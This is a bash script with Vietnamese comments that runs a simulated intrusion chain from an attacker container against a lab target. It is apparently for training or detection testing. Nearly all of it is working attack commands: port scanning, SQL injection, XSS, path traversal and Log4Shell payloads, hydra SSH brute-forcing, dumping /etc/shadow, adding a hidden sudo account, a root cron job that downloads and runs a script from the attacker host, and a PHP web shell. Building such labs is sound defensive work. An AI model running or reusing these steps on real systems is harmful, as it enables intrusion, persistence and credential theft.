#!/bin/bash
# Chuỗi tấn công mô phỏng — chạy BÊN TRONG máy "kali" của lab, chỉ nhắm vào web01.
#   docker compose exec attacker bash /scenarios/attack_chain.sh [all|recon|web|brute|post]
set -u
T=${TARGET:-victim}
W=/scenarios/wordlists
USER_OK=deploy

mark() { echo; echo "==== [$(date -u +%H:%M:%S) UTC] $* ===="; echo "$(date -u +%FT%TZ) $*" >> /evidence/attack_timeline.txt; }
SSH="sshpass -p Summer2024! ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR"

recon() {
  mark "GD1 Trinh sat: quet cong va dich vu (T1046)"
  nmap -sS -sV -p 1-1000 "$T"
}

web() {
  mark "GD2 Tan cong web: quet thu muc, SQLi, XSS, Path Traversal, Log4Shell (T1190/T1595)"
  for p in admin .env .git/config wp-login.php phpmyadmin backup.zip config.php server-status robots.txt \
           console actuator/env .htpasswd db.sql shell.php login uploads api test old dev; do
    curl -s -o /dev/null -A "Mozilla/5.0 (Nikto/2.5.0)" "http://$T/$p"
  done
  curl -s -o /dev/null "http://$T/index.html?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--"
  curl -s -o /dev/null "http://$T/index.html?id=1%20AND%201=1%20UNION%20SELECT%20null,version()--"
  curl -s -o /dev/null "http://$T/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E"
  curl -s -o /dev/null --path-as-is "http://$T/download?file=../../../../etc/passwd"
  curl -s -o /dev/null -g "http://$T/?x=\${jndi:ldap://kali:1389/a}"
}

brute() {
  mark "GD3 Do mat khau SSH (T1110.001): sai nhieu lan roi doan dung"
  hydra -L "$W/users.txt" -P "$W/common.txt" -t 4 -f -I "ssh://$T" 2>&1 | tail -3
  sleep 3
  hydra -l "$USER_OK" -P "$W/targeted.txt" -t 4 -f -I "ssh://$T" 2>&1 | tail -3
  sleep 3
  mark "GD4 Dang nhap bang mat khau vua doan duoc (T1078)"
  $SSH "$USER_OK@$T" 'id; whoami; uname -a'
}

post() {
  mark "GD5 Hau xam nhap: leo thang quyen, tao tai khoan an, cai cron, tha web shell"
  $SSH "$USER_OK@$T" 'echo Summer2024! | sudo -S -p "" cat /etc/shadow | head -2'
  $SSH "$USER_OK@$T" 'echo Summer2024! | sudo -S -p "" useradd -m -s /bin/bash support_svc'
  $SSH "$USER_OK@$T" 'echo Summer2024! | sudo -S -p "" usermod -aG sudo support_svc'
  $SSH "$USER_OK@$T" 'echo Summer2024! | sudo -S -p "" sh -c "echo \"*/5 * * * * root curl -s http://kali:8000/u.sh | sh\" > /etc/cron.d/system-update"'
  $SSH "$USER_OK@$T" 'echo Summer2024! | sudo -S -p "" sh -c "echo \"<?php echo shell_exec(\\\$_GET[\\\"c\\\"]); ?>\" > /var/www/html/health.php"'
}

case "${1:-all}" in
  recon) recon ;;
  web)   web ;;
  brute) brute ;;
  post)  post ;;
  all)   : > /evidence/attack_timeline.txt; recon; sleep 5; web; sleep 5; brute; sleep 5; post ;;
  *)     echo "usage: $0 [all|recon|web|brute|post]"; exit 1 ;;
esac
mark "Ket thuc ($1)"
